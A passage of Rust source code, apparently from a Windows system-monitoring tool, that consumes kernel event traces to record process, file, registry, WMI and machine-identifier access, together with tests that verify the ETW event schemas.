                    .position(|v| matches!(v.name.as_str(), "CapturedDataSize" | "CapturedData"))
                {
                    schema.fields.truncate(i);
                }
            }
            Arc::new(schema)
        });
        self.schemas.borrow_mut().insert(key, s.clone());
        s
    }

    fn on_process(&self, id: u16, f: &Fields, time: u64) {
        let Some(pid) = f.num("ProcessID") else { return };
        let pid = pid as u32;
        if let Some(a) = &self.activity {
            use crate::activity::Kind;
            let event = if id == 1 {
                Kind::Start {
                    created: f.num("CreateTime").unwrap_or(0),
                    parent: f.num("ParentProcessID").unwrap_or(0) as u32,
                    path: f.text("ImageName").map(|n| dos_path(&n, &self.devices)).unwrap_or_default(),
                }
            } else {
                Kind::Exit
            };
            a.send(pid, time, event, 0, 0);
        }
        self.images.borrow_mut().remove(&pid);
        if self.identifiers {
            self.id_files.borrow_mut().retain(|_, entry| entry.0 != pid);
        }
        self.read_pids.borrow_mut().1.remove(&pid);
        if id == 1 {
            if let Some(log) = &self.loads {
                log.process_started(pid);
            }
            if let Some(t) = &self.threads {
                t.borrow_mut().process_started(pid);
            }
        }
        // Read before the process ends: the kernel session may give it too
        let command_line = (id == 1 && self.procs.is_some())
            .then(|| crate::scan::system::process_path_and_command_line(pid).1)
            .flatten()
            .filter(|c| !c.trim().is_empty());
        let mut st = self.shared.lock();
        match id {
            1 => {
                let image = f.text("ImageName").map(|n| dos_path(&n, &self.devices)).unwrap_or_default();
                let p = Process {
                    pid,
                    parent: f.num("ParentProcessID").unwrap_or(0) as u32,
                    image: Arc::from(if image.is_empty() { format!("process {}", pid) } else { image }),
                    started: time,
                    exited: None,
                };
                if let Some(log) = &self.procs {
                    let parent_image = st.by_pid.get(&p.parent).map(|x| x.image.clone()).unwrap_or_else(|| Arc::from(""));
                    log.started(crate::proclog::Started {
                        pid,
                        parent: p.parent,
                        image: p.image.clone(),
                        parent_image,
                        command_line: command_line.map(|c| Arc::from(c.trim())),
                        started: time,
                        exited: None,
                        exit_code: None,
                        elevated: f.num("ProcessTokenIsElevated").map(|e| e != 0),
                    });
                }
                if self.shared.keep_all {
                    st.history.push(p.clone());
                }
                st.by_pid.insert(pid, p);
            }
            2 => {
                if let Some(log) = &self.procs {
                    log.exited(pid, time, f.num("ExitCode").map(|c| c as u32));
                }
                if let Some(p) = st.by_pid.get_mut(&pid) {
                    p.exited = Some(time);
                }
                if self.shared.keep_all {
                    if let Some(p) = st.history.iter_mut().rev().find(|p| p.pid == pid && p.exited.is_none()) {
                        p.exited = Some(time);
                    }
                }
            }
            _ => {}
        }
        self.prune(&mut st, time);
    }

    fn on_file(&self, id: u16, f: &Fields, pid: u32, time: u64) {
        if let Some(a) = self.activity.as_ref().filter(|a| a.files && pid != self.own_pid) {
            use crate::activity::Kind;
            if matches!(id, 15 | 16) {
                let path = f.num("FileKey").and_then(|k| self.names.borrow().get(&k).map(|n| n.upper.to_string())).unwrap_or_default();
                let kind = if id == 15 { Kind::Read(path) } else { Kind::Write(path) };
                a.send(pid, time, kind, f.num("IOSize").or_else(|| f.num("IoSize")).unwrap_or_default(), 0);
            } else if matches!(id, 26 | 27 | 30) {
                if let Some(name) = f.text(if id == 30 { "FileName" } else { "FilePath" }) {
                    let path = dos_path(&name, &self.devices);
                    let kind = match id { 30 => Kind::Create(path), 26 => Kind::Delete(path), _ => Kind::Rename(path) };
                    a.send(pid, time, kind, 0, 0);
                }
            }
        }
        match id {
            // NameCreate: the name of a file key, given when the file is first opened
            10 => {
                let (Some(key), Some(name)) = (f.num("FileKey"), f.text("FileName")) else { return };
                let mut names = self.names.borrow_mut();
                if names.len() >= MAX_FILE_NAMES {
                    names.clear();
                }
                let path = dos_path(&name, &self.devices);
                let upper: Arc<str> = Arc::from(path.to_uppercase());
                let (path, kind) = match self.reads {
                    Some(_) => (Some(Arc::from(path)), crate::reads::sensitive(&upper)),
                    None => (None, None),
                };
                names.insert(key, FileName { upper, path, kind });
                return;
            }
            // NameDelete: the file key is gone
            11 => {
                if let Some(key) = f.num("FileKey") {
                    self.names.borrow_mut().remove(&key);
                }
                return;
            }
            12 if self.identifiers => return self.on_id_file_open(f, pid, time),
            15 => return self.on_read(f, pid, time),
            _ => {}
        }
        let mut st = self.shared.lock();
        match id {
            // Write. Not DeltaScope's own: it writes only its own files (copies of new files, logs,
            // snapshots), which it creates and renames by name; and a write names its file by the
            // kernel's file key, which Windows gives again to another file once one is gone, so the
            // copy of a file an installer had just replaced could be taken for a write to it
            16 => {
                if pid == self.own_pid {
                    return;
                }
                let Some(key) = f.num("FileKey") else { return };
                let Some(upper) = self.names.borrow().get(&key).map(|n| n.upper.clone()) else { return };
                let image = self.image(&st, pid);
                st.files.entry(upper).or_default().add(pid, &image, time);
            }
            // DeletePath, RenamePath (the path before the rename), CreateNewFile
            _ => {
                let Some(name) = f.text(if id == 30 { "FileName" } else { "FilePath" }) else { return };
                let path = dos_path(&name, &self.devices);
                let image = self.image(&st, pid);
                let upper: Arc<str> = Arc::from(path.to_uppercase());
                st.files.entry(upper).or_default().add(pid, &image, time);
            }
        }
        self.prune(&mut st, time);
    }

    fn identifier(&self, pid: u32, time: u64, access: Access) {
        if !self.identifiers || pid <= SYSTEM_PID || pid == u32::MAX || pid == self.own_pid {
            return;
        }
        if let Some(tap) = &self.activity {
            tap.send(pid, time, crate::activity::Kind::Identifier(access.clone()), 0, 0);
        }
        let alert = self.alerts.matches(access.outcome) && {
            let started = self.shared.lock().by_pid.get(&pid).map_or(0, |p| p.started);
            let mut last = self.last_alert.borrow_mut();
            if last.len() >= 20_000 {
                last.clear();
            }
            let key = (pid, started, access.outcome);
            let notify = last.get(&key).is_none_or(|t| time.saturating_sub(*t) >= 60 * 10_000_000);
            if notify {
                last.insert(key, time);
            }
            notify
        };
        self.notice(Notice::Identifier {
            pid,
            program: self.cached_image(pid),
            access,
            alert,
            time,
        });
    }

    fn on_wmi(&self, f: &Fields, id: u16, time: u64) {
        // The event header usually belongs to the WMI broker. A remote
        // client's process number must never resolve to a local process.
        let local = match f.num("IsLocal") {
            Some(n) => n != 0,
            None => {
                !self.machine.is_empty()
                    && f.text("ClientMachine")
                        .is_some_and(|s| s.trim_start_matches('\\').eq_ignore_ascii_case(&self.machine))
            }
        };
        if !local {
            return;
        }
        let Some(pid) = f.num("ClientProcessId").and_then(|v| u32::try_from(v).ok()) else {
            return;
        };
        if pid == self.own_pid {
            return;
        }
        let error = if id == 5858 {
            let Some(status) = f.num("ResultCode") else { return };
            Some(status as u32)
        } else {
            None
        };
        if let Some(access) = f.text("Operation").and_then(|s| Access::wmi(&s, error)) {
            if let Some(birth) = f.num("ClientProcessCreationTime").filter(|&t| t > 0) {
                if self
                    .shared
                    .lock()
                    .by_pid
                    .get(&pid)
                    .is_some_and(|p| p.started > birth && p.started - birth > 10_000_000)
                {
                    return;
                }
            }
            self.identifier(pid, time, access);
        }
    }

    fn on_registry(&self, id: u16, f: &Fields, pid: u32, time: u64) {
        let query = matches!(id, 7 | 9 | 10);
        if query && (!self.identifiers || f.num("Status").is_none() || pid <= SYSTEM_PID) {
            return;
        }
        // Only the first index. Skip the usual end-of-list result (STATUS_NO_MORE_ENTRIES).
        if id == 9 && (f.num("Index") != Some(0) || f.num("Status") == Some(0x8000001a)) {
            return;
        }
        let e = RegEvent::read(id, f);
        let name = self.registry_event(&e, pid, time);
        if query {
            return;
        }
        if let Some(d) = &self.dump {
            let image = self.image(&self.shared.lock(), pid);
            d.borrow_mut().write(&e, pid, &image, time, name.as_deref());
        }
    }

    /// Remembers who created, wrote or deleted which key or value. Returns the full name of the
    /// key ("\REGISTRY\…"), when it is known.
    fn registry_event(&self, e: &RegEvent, pid: u32, time: u64) -> Option<String> {
        if matches!(e.id, 7 | 9 | 10) {
            // Handle queries before the writers' success gate. Never let an
            // unresolved read reach the fallback for writes to unnamed keys.
            if !self.identifiers {
                return None;
            }
            let name = absolute_key(&e.key_name).or_else(|| {
                if e.key_object == 0 {
                    return None;
                }
                self.key_names.borrow_mut().get(e.key_object).map(|s| s.to_string())
            });
            let path = name.as_deref().and_then(|key| reg_path(key, &self.user_sid));
            let access = if e.id == 7 {
                Access::registry(path.as_deref(), &e.value_name, e.status as u32)
            } else {
                path.as_deref()
                    .and_then(|path| Access::registry_list(path, e.status as u32, e.id == 10))
            };
            if let Some(a) = access {
                self.identifier(pid, time, a);
            }
            return name;
        }
        if e.status != 0 {
            if self.identifiers && e.id == 2 && matches!(e.status, 5 | 0xc0000022) {
                if let Some(a) = self
                    .opened_name(e)
                    .and_then(|name| reg_path(&name, &self.user_sid))
                    .and_then(|path| Access::denied_key(&path, e.status as u32))
                {
                    self.identifier(pid, time, a);
                }
            }
            return None;
        }
        let name = match e.id {
            // OpenKey and CreateKey: the name of the key object, often relative to the key it was
            // opened from (whose object is known from an earlier event)
            1 | 2 => {
                let name = self.opened_name(e);
                // Windows reuses the addresses of key objects at once: an object that cannot be
                // named may have been another key's, whose name must not stay
                if e.key_object != 0 {
                    let mut names = self.key_names.borrow_mut();
                    match &name {
                        Some(n) => names.insert(e.key_object, Arc::from(n.as_str())),
                        None => names.remove(e.key_object),
                    }
                }
                let name = name?;
                // CreateKey: only the keys it really created
                if e.id == 2 || e.disposition != 1 {
                    return Some(name);
                }
                name
            }
            _ => {
                let known = || if e.key_object != 0 { self.key_names.borrow_mut().get(e.key_object) } else { None };
                match absolute_key(&e.key_name).or_else(|| known().map(|n| n.to_string())) {
                    Some(n) => n,
                    None => {
                        // A key opened before the trace started: remembered by the value's name
                        if matches!(e.id, 5 | 6) {
                            self.unnamed(e, pid, time);
                        }
                        return None;
                    }
                }
            }
        };
        let value = matches!(e.id, 5 | 6).then_some(e.value_name.as_str());
        if let Some(key) = reg_path(&name, &self.user_sid) {
            let id = key_id(&key, value);
            let mut st = self.shared.lock();
            let image = self.image(&st, pid);
            st.keys.entry(id.into_boxed_str()).or_default().add(pid, &image, time);
            self.prune(&mut st, time);
        }
        Some(name)
    }

    fn opened_name(&self, e: &RegEvent) -> Option<String> {
        absolute_key(&e.relative_name).or_else(|| {
            let base = match absolute_key(&e.base_name) {
                Some(b) => b,
                None if e.base_object != 0 => self.key_names.borrow_mut().get(e.base_object)?.to_string(),
                None => return None,
            };
            Some(join_key(&base, &e.relative_name))
        })
    }

    fn unnamed(&self, e: &RegEvent, pid: u32, time: u64) {
        let id = format!("{}\u{1}{}", e.value_name, e.key_name.trim_matches('\\')).to_uppercase();
        let mut st = self.shared.lock();
        if st.unnamed.len() >= MAX_UNNAMED && !st.unnamed.contains_key(id.as_str()) {
            st.unnamed.clear();
        }
        let image = self.image(&st, pid);
        st.unnamed.entry(id.into_boxed_str()).or_default().add(pid, &image, time);
        self.prune(&mut st, time);
    }

    fn image(&self, st: &State, pid: u32) -> Arc<str> {
        match st.by_pid.get(&pid) {
            Some(p) => p.image.clone(),
            None if pid == SYSTEM_PID => Arc::from("System"),
            None => Arc::from(format!("process {}", pid)),
        }
    }

    /// The live monitor keeps only the last few minutes.
    fn prune(&self, st: &mut State, now: u64) {
        if self.shared.keep_all || now < st.last_prune + 10_000_000 {
            return;
        }
        st.last_prune = now;
        let old = now.saturating_sub(RETENTION);
        st.files.retain(|_, w| {
            w.0.retain(|a| a.time >= old);
            !w.0.is_empty()
        });
        st.keys.retain(|_, w| {
            w.0.retain(|a| a.time >= old);
            !w.0.is_empty()
        });
        st.unnamed.retain(|_, w| {
            w.0.retain(|a| a.time >= old);
            !w.0.is_empty()
        });
        st.by_pid.retain(|_, p| p.exited.is_none_or(|t| t >= old));
    }
}

// ---------------------------------------------------------------------------------------------
// Decoding
// ---------------------------------------------------------------------------------------------

struct Field {
    name: String,
    in_type: u16,
    flags: i32,
    /// Fixed count, or the index of the field that holds it.
    count: u16,
    /// Fixed length, or the index of the field that holds it.
    length: u16,
}

struct Schema {
    fields: Vec<Field>,
}

/// The schema of an event, from Windows' description of it.
unsafe fn event_info(rec: &EVENT_RECORD) -> Option<Schema> {
    let mut size = 0u32;
    TdhGetEventInformation(rec, 0, null(), null_mut(), &mut size);
    if size == 0 {
        return None;
    }
    let mut buf = vec![0u64; (size as usize).div_ceil(8)];
    if TdhGetEventInformation(rec, 0, null(), buf.as_mut_ptr() as *mut TRACE_EVENT_INFO, &mut size) != 0 {
        return None;
    }
    Some(schema_from(buf.as_ptr() as *const TRACE_EVENT_INFO))
}

unsafe fn schema_from(info: *const TRACE_EVENT_INFO) -> Schema {
    let base = info as *const u8;
    let n = (*info).TopLevelPropertyCount as usize;
    let props = std::ptr::addr_of!((*info).EventPropertyInfoArray) as *const windows_sys::Win32::System::Diagnostics::Etw::EVENT_PROPERTY_INFO;
    let mut fields = Vec::with_capacity(n);
    for i in 0..n {
        let p = &*props.add(i);
        let name = if p.NameOffset == 0 { String::new() } else { win::from_wide_ptr(base.add(p.NameOffset as usize) as *const u16) };
        fields.push(Field {
            name,
            in_type: p.Anonymous1.nonStructType.InType,
            flags: p.Flags,
            count: p.Anonymous2.count,
            length: p.Anonymous3.length,
        });
    }
    Schema { fields }
}

enum Value<'a> {
    Num(u64),
    Text(String),
    /// A binary field (an IPv6 address, what an antimalware scan saw), in the event's own data:
    /// as long as the event allows (64 KB at most, the size of the session's buffers)
    Bytes(&'a [u8]),
    Other,
}

/// The decoded fields of one event, up to the first one that cannot be decoded.
struct Fields<'a> {
    schema: &'a Schema,
    values: Vec<Value<'a>>,
}

impl<'a> Fields<'a> {
    fn decode(schema: &'a Schema, data: &'a [u8], ptr: usize) -> Fields<'a> {
        let mut values: Vec<Value<'a>> = Vec::with_capacity(schema.fields.len());
        let mut off = 0usize;
        for f in &schema.fields {
            let num_at = |i: u16| match values.get(i as usize) {
                Some(Value::Num(n)) => Some(*n as usize),
                _ => None,
            };
            if f.flags & PropertyStruct != 0 {
                break;
            }
            let count = if f.flags & PropertyParamCount != 0 { num_at(f.count) } else { Some(f.count.max(1) as usize) };
            let Some(count) = count else { break };
            let length = if f.flags & PropertyParamLength != 0 { num_at(f.length) } else { Some(f.length as usize) };
            let Some(length) = length else { break };
            let rest = data.get(off..).unwrap_or(&[]);
            let Some((size, value)) = read_value(f.in_type, rest, ptr, count, length) else { break };
            values.push(value);
            off += size;
            if off > data.len() {
                values.pop();
                break;
            }
        }
        Fields { schema, values }
    }

    fn index(&self, name: &str) -> Option<usize> {
        self.schema.fields.iter().position(|f| f.name == name)
    }

    fn num(&self, name: &str) -> Option<u64> {
        match self.values.get(self.index(name)?)? {
            Value::Num(n) => Some(*n),
            _ => None,
        }
    }

    fn text(&self, name: &str) -> Option<String> {
        self.text_ref(name).map(str::to_owned)
    }

    fn text_ref(&self, name: &str) -> Option<&str> {
        match self.values.get(self.index(name)?)? {
            Value::Text(s) => Some(s),
            _ => None,
        }
    }

    fn bytes(&self, name: &str) -> Option<&[u8]> {
        match self.values.get(self.index(name)?)? {
            Value::Bytes(b) => Some(b),
            _ => None,
        }
    }
}

/// Size and value of one field (TDH_INTYPE_*). None: unknown type or not enough data.
fn read_value<'a>(in_type: u16, data: &'a [u8], ptr: usize, count: usize, length: usize) -> Option<(usize, Value<'a>)> {
    let fixed = |n: usize| -> Option<(usize, Value<'a>)> {
        let total = n.checked_mul(count)?;
        let b = data.get(..total)?;
        let v = if count == 1 && n <= 8 {
            let mut x = [0u8; 8];
            x[..n].copy_from_slice(b);
            Value::Num(u64::from_le_bytes(x))
        } else {
            Value::Other
        };
        Some((total, v))
    };
    match in_type {
        // UNICODESTRING: fixed length in characters, else up to a null character
        1 => {
            if count != 1 {
                return None;
            }
            let chars = if length > 0 {
                length
            } else {
                let mut i = 0;
                loop {
                    let c = data.get(i * 2..i * 2 + 2)?;
                    if c == [0, 0] {
                        break i + 1;
                    }
                    i += 1;
                }
            };
            let b = data.get(..chars * 2)?;
            let u: Vec<u16> = b.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).take_while(|&c| c != 0).collect();
            Some((chars * 2, Value::Text(String::from_utf16_lossy(&u))))
        }
        // ANSISTRING
        2 => {
            if count != 1 {
                return None;
            }
            let n = if length > 0 { length } else { data.iter().position(|&b| b == 0)? + 1 };
            let b = data.get(..n)?;
            let s: Vec<u8> = b.iter().copied().take_while(|&c| c != 0).collect();
            Some((n, Value::Text(String::from_utf8_lossy(&s).into_owned())))
        }
        3 | 4 => fixed(1),
        5 | 6 => fixed(2),
        7 | 8 | 11 | 13 | 20 => fixed(4),
        9 | 10 | 12 | 17 | 21 => fixed(8),
        14 => {
            let n = length.checked_mul(count)?;
            Some((n, Value::Bytes(data.get(..n)?)))
        }
        15 | 18 => fixed(16),
        16 | 29 => fixed(ptr),
        // SID
        19 => {
            if count != 1 {
                return None;
            }
            let n = 8 + 4 * *data.get(1)? as usize;
            data.get(..n)?;
            Some((n, Value::Other))
        }
        // WBEMSID: a TOKEN_USER (two pointers) then the SID; 4 bytes of zeros when there is none
        31 | 310 => {
            if count != 1 {
                return None;
            }
            if data.get(..4)? == [0, 0, 0, 0] {
                return Some((4, Value::Other));
            }
            let n = 2 * ptr + 8 + 4 * *data.get(2 * ptr + 1)? as usize;
            data.get(..n)?;
            Some((n, Value::Other))
        }
        // SIZET
        308 => fixed(ptr),
        // COUNTEDSTRING, COUNTEDANSISTRING: a 16-bit length in bytes first
        22 | 23 => {
            if count != 1 {
                return None;
            }
            let n = u16::from_le_bytes([*data.first()?, *data.get(1)?]) as usize;
            let b = data.get(2..2 + n)?;
            let s = if in_type == 22 {
                let u: Vec<u16> = b.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).collect();
                String::from_utf16_lossy(&u)
            } else {
                String::from_utf8_lossy(b).into_owned()
            };
            Some((2 + n, Value::Text(s)))
        }
        _ => None,
    }
}

// ---------------------------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use windows_sys::Win32::System::Diagnostics::Etw::{
        TdhEnumerateManifestProviderEvents, TdhGetManifestEventInformation, EVENT_DESCRIPTOR, PROVIDER_EVENT_INFO,
    };

    /// (event id, version, fields as (name, input type), keywords)
    type Event = (u16, u8, Vec<(String, u16)>, u64);

    /// The fields of every version of these events, from the schemas installed with Windows.
    fn manifest(provider: &GUID, ids: &[u16]) -> Vec<Event> {
        let mut out = Vec::new();
        unsafe {
            let mut size = 0u32;
            TdhEnumerateManifestProviderEvents(provider, null_mut(), &mut size);
            assert!(size > 0, "no schema for this provider");
            let mut buf = vec![0u64; (size as usize).div_ceil(8)];
            let info = buf.as_mut_ptr() as *mut PROVIDER_EVENT_INFO;
            assert_eq!(TdhEnumerateManifestProviderEvents(provider, info, &mut size), 0);
            let n = (*info).NumberOfEvents as usize;
            let list = std::ptr::addr_of!((*info).EventDescriptorsArray) as *const EVENT_DESCRIPTOR;
            for i in 0..n {
                let d = &*list.add(i);
                if !ids.contains(&d.Id) {
                    continue;
                }
                let mut sz = 0u32;
                TdhGetManifestEventInformation(provider, d, null_mut(), &mut sz);
                let mut b = vec![0u64; (sz as usize).div_ceil(8)];
                if TdhGetManifestEventInformation(provider, d, b.as_mut_ptr() as *mut TRACE_EVENT_INFO, &mut sz) != 0 {
                    continue;
                }
                let s = schema_from(b.as_ptr() as *const TRACE_EVENT_INFO);
                out.push((d.Id, d.Version, s.fields.iter().map(|f| (f.name.clone(), f.in_type)).collect(), d.Keyword));
            }
        }
        out
    }

    fn has(events: &[Event], id: u16, names: &[&str]) {
        let latest = events.iter().filter(|e| e.0 == id).max_by_key(|e| e.1).unwrap_or_else(|| panic!("event {} missing", id));
        for n in names {
            assert!(latest.2.iter().any(|f| f.0 == *n), "event {} v{} has no {}: {:?}", id, latest.1, n, latest.2);
        }
    }

    /// The message and level of these events, from the schemas installed with Windows.
    fn messages(provider: &GUID, ids: &[u16]) {
        unsafe {
            let mut size = 0u32;
            TdhEnumerateManifestProviderEvents(provider, null_mut(), &mut size);
            let mut buf = vec![0u64; (size as usize).div_ceil(8)];
            let info = buf.as_mut_ptr() as *mut PROVIDER_EVENT_INFO;
            assert_eq!(TdhEnumerateManifestProviderEvents(provider, info, &mut size), 0);
            let list = std::ptr::addr_of!((*info).EventDescriptorsArray) as *const EVENT_DESCRIPTOR;
            for i in 0..(*info).NumberOfEvents as usize {
                let d = &*list.add(i);
                if !ids.contains(&d.Id) {
                    continue;
                }
                let mut sz = 0u32;
                TdhGetManifestEventInformation(provider, d, null_mut(), &mut sz);
                let mut b = vec![0u64; (sz as usize).div_ceil(8)];
                let t = b.as_mut_ptr() as *mut TRACE_EVENT_INFO;
                if TdhGetManifestEventInformation(provider, d, t, &mut sz) != 0 {
                    continue;
                }
                let off = (*t).EventMessageOffset as usize;
                let msg = if off == 0 { String::new() } else { win::from_wide_ptr((b.as_ptr() as *const u8).add(off) as *const u16) };
                println!("msg {} v{} level {}: {}", d.Id, d.Version, d.Level, msg.trim());
            }
        }
    }

    /// The network fields the consumer reads exist, and the keywords cover the events.
    #[test]
    fn network_schemas_have_the_fields_we_read() {
        let net = manifest(&NETWORK_PROVIDER, &NETWORK_EVENTS);
        for id in NETWORK_EVENTS {
            has(&net, id, &["PID", "size", "daddr", "saddr", "dport", "sport"]);
        }
        let dns = manifest(&DNS_PROVIDER, &DNS_EVENTS);
        has(&dns, 3008, &["QueryName", "QueryStatus", "QueryResults"]);
        has(&dns, 3020, &["QueryName", "QueryResults"]);
        for e in net.iter() {
            assert!(e.3 & NETWORK_KEYWORDS != 0, "network event {} keywords {:#x}", e.0, e.3);
            // The addresses: 4 bytes for IPv4 (UINT32), binary for IPv6
            let daddr = e.2.iter().find(|f| f.0 == "daddr").unwrap().1;
            assert_eq!(daddr, if matches!(e.0, 26..=31 | 58 | 59) { 14 } else { 8 }, "event {}", e.0);
        }
        for e in dns.iter() {
            assert!(e.3 & DNS_KEYWORDS != 0, "DNS event {} keywords {:#x}", e.0, e.3);
        }
    }

    #[test]
    #[ignore = "prints the network schemas"]
    fn network_schemas() {
        messages(&NETWORK_PROVIDER, &[10, 11, 12, 13, 15, 26, 27, 28, 29, 31, 42, 43, 58, 59]);
        messages(&DNS_PROVIDER, &[3006, 3008, 3020]);
        for e in manifest(&NETWORK_PROVIDER, &[10, 11, 12, 13, 15, 26, 27, 28, 29, 31, 42, 43, 58, 59]) {
            println!("net {} v{} keywords {:#x}: {:?}", e.0, e.1, e.3, e.2.iter().map(|f| format!("{}:{}", f.0, f.1)).collect::<Vec<_>>());
        }
        for e in manifest(&DNS_PROVIDER, &[3006, 3008, 3020]) {
            println!("dns {} v{} keywords {:#x}: {:?}", e.0, e.1, e.3, e.2.iter().map(|f| format!("{}:{}", f.0, f.1)).collect::<Vec<_>>());
        }
    }

    /// The fields the consumer reads exist in the schemas of this version of Windows.
    #[test]
    fn schemas_have_the_fields_we_read() {
        let file = manifest(&FILE_PROVIDER, &[10, 11, 12, 15, 16, 26, 27, 30]);
        let reg = manifest(&REGISTRY_PROVIDER, &[1, 2, 3, 5, 6, 7, 9, 10, 15]);
        let proc = manifest(&PROCESS_PROVIDER, &[1, 2, 3, 5]);
        for (name, list) in [("file", &file), ("registry", &reg), ("process", &proc)] {
            for e in list.iter() {
                println!("{} {} v{} keywords {:#x}: {:?}", name, e.0, e.1, e.3, e.2.iter().map(|f| format!("{}:{}", f.0, f.1)).collect::<Vec<_>>());
            }
        }
        has(&file, 10, &["FileKey", "FileName"]);
        has(&file, 11, &["FileKey"]);
        has(&file, 12, &["FileObject", "FileName"]);
        has(&file, 15, &["FileObject", "FileKey", "IOSize"]);
        has(&file, 16, &["FileKey"]);
        has(&file, 26, &["FilePath"]);
        has(&file, 27, &["FilePath"]);
        has(&file, 30, &["FileName"]);
        has(&reg, 1, &["Status", "Disposition", "BaseObject", "KeyObject", "BaseName", "RelativeName"]);
        has(&reg, 2, &["Status", "BaseObject", "KeyObject", "BaseName", "RelativeName"]);
        has(&reg, 3, &["Status", "KeyObject", "KeyName"]);
        has(&reg, 5, &["Status", "KeyObject", "KeyName", "ValueName"]);
        has(&reg, 6, &["Status", "KeyObject", "KeyName", "ValueName"]);
        has(&reg, 7, &["Status", "KeyObject", "KeyName", "ValueName"]);
        has(&reg, 9, &["Status", "KeyObject", "KeyName", "Index"]);
        has(&reg, 10, &["Status", "KeyObject", "KeyName"]);
        has(&reg, 15, &["Status", "KeyObject", "KeyName"]);
        // The keywords the session enables cover every event the consumer reads
        for (list, ids, keywords) in [
            (&file, &[10u16, 11, 16, 26, 27, 30][..], FILE_KEYWORDS),
            (&file, &[10, 11][..], FILE_NAME_KEYWORDS),
            (&file, &[12][..], FILE_OPEN_KEYWORDS),
            (&file, &[15][..], FILE_READ_KEYWORDS),
            (&reg, &[1, 2, 3, 5, 6, 15][..], REGISTRY_KEYWORDS),
            (&reg, &[7, 9, 10][..], REGISTRY_READ),
            (&proc, &[1, 2][..], PROCESS_KEYWORDS),
            (&proc, &[3][..], THREAD_KEYWORDS),
            (&proc, &[5][..], IMAGE_KEYWORDS),
        ] {
            for id in ids {
                let e = list.iter().filter(|e| e.0 == *id).max_by_key(|e| e.1).unwrap();
                assert!(e.3 & keywords & 0xFFFF_FFFF_FFFF != 0, "event {} (keywords {:#x}) is not enabled", id, e.3);
            }
        }
        has(&proc, 1, &["ProcessID", "ParentProcessID", "ImageName"]);
        has(&proc, 2, &["ProcessID"]);
        has(&proc, 3, &["ProcessID", "ThreadID", "StartAddr", "Win32StartAddr"]);
        has(&proc, 5, &["ProcessID", "ImageName", "ImageBase", "ImageSize"]);
        // The consumer reads the process a thread starts in before decoding: the first field
        for e in proc.iter().filter(|e| e.0 == 3) {
            assert_eq!(e.2.first().map(|f| (f.0.as_str(), f.1)), Some(("ProcessID", 8)), "thread start v{}", e.1);
        }
    }

    /// The PowerShell and antimalware scan fields the consumer reads exist, and the keywords the
    /// session asks for cover the events.
    #[test]
    fn script_schemas_have_the_fields_we_read() {
        let ps = manifest(&POWERSHELL_PROVIDER, &POWERSHELL_EVENTS);
        let amsi = manifest(&AMSI_PROVIDER, &AMSI_EVENTS);
        for (name, list) in [("powershell", &ps), ("amsi", &amsi)] {
            for e in list.iter() {
                println!("{} {} v{} keywords {:#x}: {:?}", name, e.0, e.1, e.3, e.2.iter().map(|f| format!("{}:{}", f.0, f.1)).collect::<Vec<_>>());
            }
        }
        has(&ps, 4104, &["MessageNumber", "MessageTotal", "ScriptBlockText", "ScriptBlockId", "Path"]);
        has(&amsi, 1101, &["scanResult", "appname", "contentname", "contentsize", "originalsize", "content"]);
        for e in ps.iter() {
            assert!(e.3 & POWERSHELL_KEYWORDS & 0xFFFF_FFFF_FFFF != 0, "PowerShell event {} keywords {:#x}", e.0, e.3);
        }
        for e in amsi.iter() {
            assert!(e.3 & AMSI_KEYWORDS & 0xFFFF_FFFF_FFFF != 0, "AMSI event {} keywords {:#x}", e.0, e.3);
            // The content is binary, its length in contentsize
            let content = e.2.iter().find(|f| f.0 == "content").unwrap();
            assert_eq!(content.1, 14, "AMSI v{} content", e.1);
        }
    }

    fn test_consumer() -> Consumer {
        Consumer {
            shared: Arc::new(Shared {
                state: Mutex::new(State::default()),
                keep_all: true,
                events: AtomicU64::new(0),
                latest: AtomicU64::new(0),
                notices_lost: AtomicU64::new(0),
            }),
            devices: Vec::new(),
            user_sid: "S-1-5-21-1-2-3-1001".into(),
            schemas: RefCell::new(HashMap::new()),
            key_names: RefCell::new(KeyNames::default()),
            id_files: RefCell::new(HashMap::new()),
            identifiers: true,
            alerts: Alerts::Off,
            machine: "test-pc".into(),
            last_alert: RefCell::new(HashMap::new()),
            dump: None,
            activity: None,
            own_pid: 0,
            net: Some(NetWatch::new(crate::netwatch::Source::Trace)),
            images: RefCell::new(HashMap::new()),
            procs: None,
            names: RefCell::new(HashMap::new()),
            windows_dlls: HashSet::new(),
            kernel_program: Arc::from(KERNEL_PROGRAM),
            loads: None,
            threads: None,
            reads: None,
            read_pids: RefCell::new((u64::MAX, HashMap::new())),
            scripts: None,
            parts: RefCell::new(Parts::default()),
            notices: None,
        }
    }

    #[test]
    fn identifier_queries_are_not_writes() {
        let mut c = test_consumer();
        let (tx, rx) = crossbeam_channel::unbounded();
        c.notices = Some(tx);
        c.alerts = Alerts::All;
        let mut e = RegEvent {
            id: 7,
            key_name: r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Cryptography".into(),
            value_name: "MACHINEGUID".into(),
            ..Default::default()
        };
        c.registry_event(&e, 22, 1);
        c.registry_event(&e, 22, 2);
        e.status = 5;
        c.registry_event(&e, 31, 3);
        e.status = 0;
        e.key_name.clear();
        c.registry_event(&e, 32, 4);
        let k = RegEvent {
            id: 2,
            relative_name: r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Cryptography".into(),
            status: 0xc0000022,
            ..Default::default()
        };
        c.registry_event(&k, 33, 5);
        use crate::id_access::{Outcome, Source};
        for (expected, source, outcome, notify) in [
            (22, Source::Registry, Outcome::Success, true),
            (22, Source::Registry, Outcome::Success, false),
            (31, Source::Registry, Outcome::Denied, true),
            (32, Source::ValueName, Outcome::Success, true),
            (33, Source::KeyOpen, Outcome::Denied, true),
        ] {
            let Notice::Identifier { pid, access, alert, .. } = rx.try_recv().unwrap() else {
                panic!()
            };
            assert_eq!((pid, access.source, access.outcome, alert), (expected, source, outcome, notify));
            if pid == 22 {
                assert_eq!(access.label, "Machine GUID");
            }
        }
        assert!(rx.is_empty());
        let st = c.shared.lock();
        assert!(st.keys.is_empty() && st.unnamed.is_empty());
    }

    #[test]
    fn settings_file_read_without_cached_name_uses_only_recent_matching_opens() {
        use crate::id_access::Source;
        let mut c = test_consumer();
        let (tx, rx) = crossbeam_channel::unbounded();
        c.notices = Some(tx);
        c.reads = Some(crate::reads::ReadLog::new());
        let schema = fields_schema(&[("FileObject", 16), ("FileName", 1)]);
